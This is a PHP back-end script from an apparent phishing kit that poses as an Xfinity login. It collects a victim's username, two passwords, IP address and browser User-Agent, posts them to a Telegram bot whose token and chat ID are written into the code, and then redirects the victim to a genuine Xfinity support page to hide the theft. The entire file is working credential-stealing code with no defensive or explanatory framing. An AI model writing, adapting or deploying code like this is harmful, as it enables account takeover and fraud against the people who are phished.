<?php
session_start();
if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST["password2"])) {
    $_SESSION["password2"] = $_POST["password2"];
}
$user = isset($_SESSION["user"]) ? $_SESSION["user"] : "";
$password = isset($_SESSION["password"]) ? $_SESSION["password"] : "";
$password2 = isset($_SESSION["password2"]) ? $_SESSION["password2"] : "";
 // Get the user's IP address and User-Agent
    $ip = $_SERVER['REMOTE_ADDR'];
    $userAgent = $_SERVER['HTTP_USER_AGENT'];
$message = "New message \n\nUsername: " . $user . "\n\nPassword1: " . $password . "\n\nPassword2: " . $password2 . "\n\n";
 $message .= "IP: " . $ip . "\n";
    $message .= "UserAgent: " . $userAgent . "\n";

// Replace with your bot's token
$botToken = "7543025522:AAH4u4UGCfIDNRitp5lTz5DHpo9vGksoTik"; 
// Replace with your personal chat ID (or a group/chat ID)
$chatId = "6894281987";

// Telegram API URL
$url = "https://api.telegram.org/bot$botToken/sendMessage";

// Data to send via POST
$data = [
    'chat_id' => $chatId,
    'text' => $message
];

// Use cURL to send the message
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

$response = curl_exec($ch);

if (curl_errno($ch)){
}else{
    header("Location: https://www.xfinity.com/support/articles/connect-voicemail-capacity");
    exit();

}
curl_close($ch);
?>

